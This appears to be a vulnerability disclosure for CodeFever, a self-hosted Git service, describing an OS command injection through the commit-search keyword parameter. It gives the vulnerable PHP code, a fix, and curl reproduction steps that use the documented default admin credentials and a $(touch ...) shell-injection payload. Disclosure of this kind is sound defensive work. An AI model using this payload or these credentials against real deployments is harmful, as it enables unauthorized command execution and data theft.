https://github.com/PGYER/codefever

## Finding 1: Commit-search keyword parameter is concatenated unescaped into a shell command, giving any registered user remote code execution as the web server user

## Disclosure

 - 22 Oct 2026 - reported through a GitHub private security advisory https://github.com/PGYER/codefever/security/advisories/GHSA-92g8-h469-c5h2
 - 23 Oct 2026 - advisory closed by maintainer, not published
 - 17 Nov 2026 - the `keyword` value is now quoted with `escapeshellarg()` in commit [3b7fc8d](https://github.com/PGYER/codefever/commit/3b7fc8d72673bf2d6dff6436d27967143bc14b90) ("Quote Git shell operands and reject injected options")
 - 29 Dec 2026 - disclosed

<img width="1004" height="788" alt="image" src="https://github.com/user-attachments/assets/ef49f31b-8fee-46dc-b3b5-aad37959d1cc" />


### Version

Commit `9153763dfe3aec4efef96cc135d757c0954c27da` and earlier (tested on the published `pgyer/codefever-community-lite:latest` image with the files from that commit); fixed on `master` in 3b7fc8d

## Summary

CodeFever is a self-hosted Git hosting service (a GitLab/Gitea-style multi-tenant platform). Its commit-history search API, `GET /api/repository/commitList`, takes a `keyword` query parameter and passes it, with no shell escaping, into a `git log --grep=<keyword>` invocation that is itself built as a plain string and executed via PHP's `exec()`, which runs the full string through `/bin/sh -c`. Any authenticated user with read access to a repository (including a repository they created themselves, which any self-registered account can do by default, since `allowRegister: true` is the shipped default) can inject arbitrary shell metacharacters through `keyword` and obtain command execution as the PHP-FPM worker user on the host.

## Details

`application/controllers/api/repository.php`, `commitList_get()` reads `$keyword = $requestData['keyword'];` directly from the query string, after only checking `UAC_REPO_READ` on the target repository, and passes it to `repositoryModel->getCommits()`.

In `application/models/repository_model.php`, `getCommits()`:

```php
$revision = Command::wrapArgument($revision);
$command = GitCommand::getCommitList($revision, $path, $keyword, $page, $perpage);
```

`$revision` is passed through the project's own shell-escaping helper, `Command::wrapArgument()`, but `$path` and `$keyword` are not.

In `application/libraries/service/Git/Command.php`, `getCommitList()`:

```php
public static function getCommitList(string $branch, string $path = '', string $keyword = '', int $page = 0, int $perpage = 0)
{
    $command = ['log', $branch];
    if ($keyword) {
        array_push($command, '--grep=' . $keyword);
    }
    ...
    if ($path) {
        array_push($command, '--', $path);
    }
    return implode(self::DELIMITER, $command);
}
```

The resulting string is handed to `execCommand()`, which for `GIT_COMMAND_QUERY` builds a shell command batch (`cd {repositoryPath} && git {command}`) and executes it via `Command::batch()`:

```php
public static function batch(array $commands)
{
    $commands = implode(" &&\n", $commands);
    exec($commands, $output, $return);
    return implode("\n", $output);
}
```

`exec()` runs the full joined string through the system shell. Because `$keyword` (and `$path`) are embedded in that string with no quoting or escaping, any shell metacharacter in either parameter is interpreted by the shell before `git` ever sees it. The project's own escaping routine, `Command::wrapArgument()`, is used correctly elsewhere (e.g. the `$revision` parameter in this same function, and `GIT_COMMITTER_NAME`/`GIT_COMMITTER_EMAIL` in `mergeBranch()`), but is never applied to `$keyword` or `$path` here. The project's own unit test for this function, `tests/service/Git/Command/GetCommitListTest.php`, asserts the unescaped `--grep=fix` string construction as the expected output, confirming this is a design oversight rather than an already-triaged issue.

Reaching this code only requires `UAC_REPO_READ` on some repository, which is automatically satisfied for a repository the calling user owns (created via the self-service `/api/repository/create` endpoint). Since the shipped default configuration (`config.template.yaml`) sets `allowRegister: true`, any anonymous visitor to a default CodeFever deployment can self-register, create a repository, and immediately reach this endpoint against a repository they themselves control.

## Steps To Reproduce

Reproduced against the live application, running the current HEAD version of the four implicated files (commit `9153763dfe3aec4efef96cc135d757c0954c27da`) inside the project's own published Docker image (`pgyer/codefever-community-lite:latest`) plus MySQL 5.7.31, using the documented default admin account:

```
1. docker compose up with pgyer/codefever-community-lite:latest + mysql:5.7.31
2. Log in as the documented default admin (root@codefever.cn / 123456):
   curl -c cookies.txt -X POST http://host/user/login \
     -d "email=root@codefever.cn" -d "password=123456"
   -> {"code":0,"message":"login success","extra":{"redirect":"/repositories"}}

3. Create a repository through the real API:
   curl -b cookies.txt -X POST -H "Content-Type: application/json" \
     -d '{"displayName":"pocrepo","name":"pocrepo","description":"poc","group":"<group_key>"}' \
     http://host/api/repository/create
   -> HTTP 200, repository created, bare git repo initialized on disk

4. Push one commit to the new repository so a master branch with
   commit history exists.

5. Call the commit-search endpoint with a command-injection payload in
   keyword:
   curl -b cookies.txt -G "http://host/api/repository/commitList" \
     --data-urlencode "repository=<r_key>" \
     --data-urlencode "revision=master" \
     --data-urlencode 'keyword=$(touch /tmp/pwned_by_carfeii_poc)' \
     --data-urlencode "page=1" --data-urlencode "pagesize=5"
   -> HTTP 200 "Array"

6. Confirm execution, from outside the HTTP request entirely:
   docker exec <container> ls -la /tmp/pwned_by_carfeii_poc
   -> -rw-r--r-- 1 application application 0 Oct 22 14:14 /tmp/pwned_by_carfeii_poc
```

Before step 5, `/tmp/pwned_by_carfeii_poc` did not exist inside the container. After the single `commitList` request, the file exists, owned by the `application` user (the PHP-FPM worker's own user), confirming the `keyword` parameter reached the shell as executable syntax rather than as literal search text.

## Impact

Arbitrary OS command execution as the web server (`application`) user on any CodeFever deployment, reachable by any account that can read a repository, including a repository the attacker created in their own account moments earlier. On a default installation (self-registration enabled), this requires no privileged access at all: register, create a repository, send one authenticated request. From that foothold an attacker can read `env.yaml` (database credentials), pivot to the MySQL database backing every tenant's account/repository data, read or tamper with every other user's private repositories on disk under `git-storage/`, and use the host as a pivot point into whatever network the CodeFever instance sits on.

## Suggested fix

Apply the project's existing `Command::wrapArgument()` escaping to `$keyword` and `$path` in `repository_model.php::getCommits()` before they reach `GitCommand::getCommitList()`, the same way `$revision` is already wrapped in that function and the same way `createTag()` already wraps `$tag`/`$message`/`$commitSHA` with `escapeshellarg()`.

## CWE

CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')

## CVSS

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H, 8.8 High
